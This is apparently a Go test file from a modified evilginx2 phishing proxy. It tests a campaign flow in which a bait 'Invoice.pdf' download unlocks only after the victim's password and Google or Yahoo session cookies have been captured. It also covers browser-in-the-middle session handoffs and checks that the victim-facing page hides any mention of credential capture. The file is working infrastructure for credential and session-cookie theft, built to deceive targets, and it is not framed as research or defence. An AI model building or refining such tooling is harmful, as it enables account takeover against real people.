package core

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/kgretzky/evilginx2/database"
)

func TestCampaignDownloadGatedUntilCredentialsAndCookies(t *testing.T) {
	tmp := t.TempDir()
	cfg := testCampaignConfig()
	cfg.phishletsDir = filepath.Join(tmp, "phishlets")
	cp := cfg.GetCampaign("demo")
	cp.DownloadFile = "doc_test.pdf"
	cp.DownloadName = "Invoice.pdf"
	dir := campaignUploadsDir(cfg)
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, cp.DownloadFile), []byte("PDFDATA"), 0o600); err != nil {
		t.Fatal(err)
	}
	db, err := database.NewDatabase(filepath.Join(tmp, "dl.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = db.Close() })
	p := &HttpProxy{cfg: cfg, db: db, sessions: map[string]*Session{}, sids: map[string]int{}}

	tok, _, err := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "victim@example.com", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	get := func(path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "https://go.example.com"+path, nil)
		req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
		w := httptest.NewRecorder()
		p.serveCampaign(w, req)
		return w
	}

	// Before any session capture: waiting page with no download button/url.
	w := get("/c/demo/ready?t=" + url.QueryEscape(tok))
	if w.Code != http.StatusOK || !strings.Contains(w.Body.String(), "Preparing your document") {
		t.Fatalf("waiting page status=%d body=%.300s", w.Code, w.Body.String())
	}
	if strings.Contains(w.Body.String(), "credentials and cookies") || strings.Contains(w.Body.String(), "unlock") {
		t.Error("waiting page exposes internal capture wording")
	}
	if strings.Contains(w.Body.String(), "/c/demo/file?t=") || strings.Contains(w.Body.String(), "Download Invoice.pdf") {
		t.Error("download link exposed before capture")
	}
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok)); fw.Code != http.StatusForbidden {
		t.Errorf("file before capture status=%d, want 403", fw.Code)
	}

	// Seed an authenticated capture for the token email.
	if err := db.CreateSession("cap-1", "google", "https://accounts.example.com/lure", "ua", "198.51.100.1"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("cap-1", "victim@example.com")
	_ = db.SetSessionPassword("cap-1", "secret")
	_ = db.SetSessionCustom("cap-1", "campaign", "demo")
	_ = db.SetSessionCustom("cap-1", "lead_email", "victim@example.com")
	_ = db.SetSessionStage("cap-1", database.StageAuthenticated)
	if err := db.SetSessionCookieTokens("cap-1", map[string]map[string]*database.CookieToken{
		".google.com": {"SID": {Name: "SID", Value: "ok", Path: "/"}},
	}); err != nil {
		t.Fatal(err)
	}

	ready := get("/c/demo/ready?t=" + url.QueryEscape(tok))
	if ready.Code != http.StatusOK || !strings.Contains(ready.Body.String(), "Your document is ready") || !strings.Contains(ready.Body.String(), "/c/demo/file?t=") {
		t.Fatalf("ready page wrong: %d %.400s", ready.Code, ready.Body.String())
	}
	file := get("/c/demo/file?t=" + url.QueryEscape(tok))
	if file.Code != http.StatusOK || file.Body.String() != "PDFDATA" {
		t.Fatalf("file status=%d body=%q", file.Code, file.Body.String())
	}
	if cd := file.Header().Get("Content-Disposition"); !strings.Contains(cd, "Invoice.pdf") {
		t.Errorf("attachment disposition = %q", cd)
	}

	// Dynamic review sessions are not downloadable until verification passes.
	tok2, _, _ := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "review@example.com", time.Now())
	if err := db.CreateSession("cap-2", "dynamic", "https://go.example.com/c/demo/portal", "ua", "198.51.100.2"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("cap-2", "review@example.com")
	_ = db.SetSessionPassword("cap-2", "pw")
	_ = db.SetSessionCustom("cap-2", "campaign", "demo")
	_ = db.SetSessionCustom("cap-2", "lead_email", "review@example.com")
	_ = db.SetSessionCustom("cap-2", "verification_status", "needs_review")
	_ = db.SetSessionStage("cap-2", database.StageAuthenticated)
	_ = db.SetSessionCookieTokens("cap-2", map[string]map[string]*database.CookieToken{
		".yahoo.com": {"A1": {Name: "A1", Value: "ok", Path: "/"}},
	})
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok2)); fw.Code != http.StatusForbidden {
		t.Errorf("needs_review file status=%d, want 403", fw.Code)
	}
	_ = db.SetSessionCustom("cap-2", "verification_status", "verified")
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok2)); fw.Code != http.StatusOK {
		t.Errorf("verified dynamic file status=%d, want 200", fw.Code)
	}

	// Placeholder-token clicks (provider chosen without an email) match the
	// captured session by its stored campaign_token exactly.
	tok3, _, _ := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "visitor@example.com", time.Now())
	if err := db.CreateSession("cap-3", "google", "https://accounts.example.com/lure", "ua", "198.51.100.3"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("cap-3", "real.user@gmail.com")
	_ = db.SetSessionPassword("cap-3", "pw")
	_ = db.SetSessionCustom("cap-3", "campaign", "demo")
	_ = db.SetSessionCustom("cap-3", "campaign_token", tok3)
	_ = db.SetSessionStage("cap-3", database.StageAuthenticated)
	_ = db.SetSessionCookieTokens("cap-3", map[string]map[string]*database.CookieToken{
		".google.com": {"SID": {Name: "SID", Value: "ok", Path: "/"}},
	})
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok3)); fw.Code != http.StatusOK {
		t.Errorf("token-matched capture file status=%d, want 200", fw.Code)
	}

	// Provider redirect carries the gated return/download params.
	req := httptest.NewRequest(http.MethodGet, "https://go.example.com/c/demo?login_hint=victim%40gmail.com", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
	rw := httptest.NewRecorder()
	p.serveCampaign(rw, req)
	if rw.Code != http.StatusFound {
		t.Fatalf("provider redirect status=%d", rw.Code)
	}
	loc, _ := url.Parse(rw.Header().Get("Location"))
	if loc == nil || loc.Query().Get("dl") == "" || loc.Query().Get("back") == "" {
		t.Errorf("provider redirect missing download handoff: %q", rw.Header().Get("Location"))
	}
	if !strings.Contains(loc.Query().Get("back"), "/c/demo/ready?t=") {
		t.Errorf("back url = %q", loc.Query().Get("back"))
	}

	// Clicking a provider button without entering an email still gets a
	// campaign token and download handoff (matched later by campaign_token).
	reqNoEmail := httptest.NewRequest(http.MethodGet, "https://go.example.com/c/demo?p=google", nil)
	reqNoEmail.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
	wNoEmail := httptest.NewRecorder()
	p.serveCampaign(wNoEmail, reqNoEmail)
	if wNoEmail.Code != http.StatusFound {
		t.Fatalf("provider no-email redirect status=%d", wNoEmail.Code)
	}
	locNo, _ := url.Parse(wNoEmail.Header().Get("Location"))
	if locNo == nil || locNo.Query().Get("cid") == "" || locNo.Query().Get("back") == "" || locNo.Query().Get("dl") == "" {
		t.Errorf("provider no-email redirect missing handoff: %q", wNoEmail.Header().Get("Location"))
	}

	// Placeholder tokens (provider chosen before an email was entered) must not
	// prefill the provider with the internal visitor@ placeholder address, and
	// internal handoff params must never be forwarded to the provider.
	phTok, _, err := EncodeCampaignPlaceholderToken(cfg.GetCampaignSecret(), cp, "visitor@example.com", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if pl, err := DecodeCampaignToken(cfg.GetCampaignSecret(), phTok, time.Now()); err != nil || pl == nil || !pl.Placeholder {
		t.Fatalf("placeholder token decode = %+v err=%v", pl, err)
	}
	phLure := "/lure?cid=" + url.QueryEscape(phTok) + "&back=" + url.QueryEscape("https://go.example.com/c/demo/ready?t="+phTok) + "&dl=" + url.QueryEscape("/c/demo/file?t="+phTok)
	phReq := httptest.NewRequest(http.MethodGet, "https://accounts.example.com/Ccg?p="+url.QueryEscape(phLure), nil)
	phSlug, phEmail, phGotTok := p.campaignFromRequest(phReq)
	if phSlug != "demo" || phEmail != "" || phGotTok != phTok {
		t.Errorf("placeholder campaignFromRequest = %q,%q,%q", phSlug, phEmail, phGotTok)
	}
	bm := &BitmManager{p: p}
	startQ, _ := url.ParseQuery(bm.startQueryFor(&Phishlet{Name: "google"}, phReq))
	if startQ.Get("Email") != "" || startQ.Get("back") != "" || startQ.Get("dl") != "" || startQ.Get("cid") != "" {
		t.Errorf("placeholder start query leaked internal params / prefill: %v", startQ)
	}

	// BitM sessions parse the same handoff from the virtual lure URL.
	bs := &Session{}
	campaignApplyDownloadHandoff(bs, url.Values{"dl": {"/c/demo/file?t=abc"}, "back": {"https://go.example.com/c/demo/ready?t=abc"}})
	if !strings.Contains(bs.RedirectURL, "ready=1") || !strings.Contains(bs.RedirectURL, "https://go.example.com/c/demo/ready?t=abc") {
		t.Errorf("bitm download handoff = %q", bs.RedirectURL)
	}

	// A BitM transport request carries the lure path+query in ?p=; both the
	// campaign identity and the gated return URL must be recovered from it.
	lure := "/lure?cid=" + url.QueryEscape(tok3) + "&dl=" + url.QueryEscape("/c/demo/file?t="+tok3) +
		"&back=" + url.QueryEscape("https://go.example.com/c/demo/ready?t="+tok3)
	wsReq := httptest.NewRequest(http.MethodGet, "https://accounts.example.com/__bitm/ws?p="+url.QueryEscape(lure), nil)
	slug, _, gotTok := p.campaignFromRequest(wsReq)
	if slug != "demo" || gotTok != tok3 {
		t.Errorf("campaignFromRequest(p) slug=%q token=%q, want demo/%q", slug, gotTok, tok3)
	}
	bs2 := &Session{}
	if lp := wsReq.URL.Query().Get("p"); lp != "" {
		if vu, err := url.Parse(lp); err == nil {
			campaignApplyDownloadHandoff(bs2, vu.Query())
		}
	}
	if !strings.Contains(bs2.RedirectURL, "/c/demo/ready?t=") {
		t.Errorf("bitm p handoff = %q", bs2.RedirectURL)
	}
	_ = db.SetSessionUsername("cap-4", "other.person@gmail.com")
	_ = db.SetSessionPassword("cap-4", "pw")
	_ = db.SetSessionCustom("cap-4", "campaign", slug)
	_ = db.SetSessionCustom("cap-4", "campaign_token", gotTok)
	_ = db.SetSessionStage("cap-4", database.StageAuthenticated)
	_ = db.SetSessionCookieTokens("cap-4", map[string]map[string]*database.CookieToken{
		".google.com": {"SID": {Name: "SID", Value: "ok", Path: "/"}},
	})
	if fw := get("/c/demo/file?t=" + url.QueryEscape(gotTok)); fw.Code != http.StatusOK {
		t.Errorf("bitm p-token file status=%d, want 200", fw.Code)
	}
}

func TestCampaignDownloadLinkOnlyUnlocksForLeadEmail(t *testing.T) {
	tmp := t.TempDir()
	cfg := testCampaignConfig()
	cfg.phishletsDir = filepath.Join(tmp, "phishlets")
	cp := cfg.GetCampaign("demo")
	cp.DownloadFile = "doc_test.pdf"
	cp.DownloadName = "Invoice.pdf"
	dir := campaignUploadsDir(cfg)
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, cp.DownloadFile), []byte("PDFDATA"), 0o600); err != nil {
		t.Fatal(err)
	}
	db, err := database.NewDatabase(filepath.Join(tmp, "dl.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = db.Close() })
	p := &HttpProxy{cfg: cfg, db: db, sessions: map[string]*Session{}, sids: map[string]int{}}
	get := func(path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "https://go.example.com"+path, nil)
		req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
		w := httptest.NewRecorder()
		p.serveCampaign(w, req)
		return w
	}

	// A provider-router lead (link_only) is enough for the extra providers even
	// without a password, cookies or dynamic cookie verification.
	tok, _, _ := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "lead@protonmail.com", time.Now())
	if err := db.CreateSession("lead-1", "campaign", "https://go.example.com/c/demo", "ua", "198.51.100.9"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("lead-1", "lead@protonmail.com")
	_ = db.SetSessionCustom("lead-1", "campaign", "demo")
	_ = db.SetSessionCustom("lead-1", "campaign_token", tok)
	_ = db.SetSessionCustom("lead-1", "lead_email", "lead@protonmail.com")
	_ = db.SetSessionCustom("lead-1", "link_only", "1")
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok)); fw.Code != http.StatusOK || fw.Body.String() != "PDFDATA" {
		t.Fatalf("link-only lead file status=%d body=%q", fw.Code, fw.Body.String())
	}

	// The dynamic portal session is also link_only at creation.
	tok2, _, _ := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "lead2@protonmail.com", time.Now())
	if err := db.CreateSession("lead-2", "dynamic", "https://go.example.com/c/demo/portal", "ua", "198.51.100.10"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("lead-2", "lead2@protonmail.com")
	_ = db.SetSessionCustom("lead-2", "campaign", "demo")
	_ = db.SetSessionCustom("lead-2", "campaign_token", tok2)
	_ = db.SetSessionCustom("lead-2", "lead_email", "lead2@protonmail.com")
	_ = db.SetSessionCustom("lead-2", "link_only", "1")
	_ = db.SetSessionCustom("lead-2", "verification_status", "pending")
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok2)); fw.Code != http.StatusOK {
		t.Fatalf("link-only dynamic file status=%d", fw.Code)
	}
}
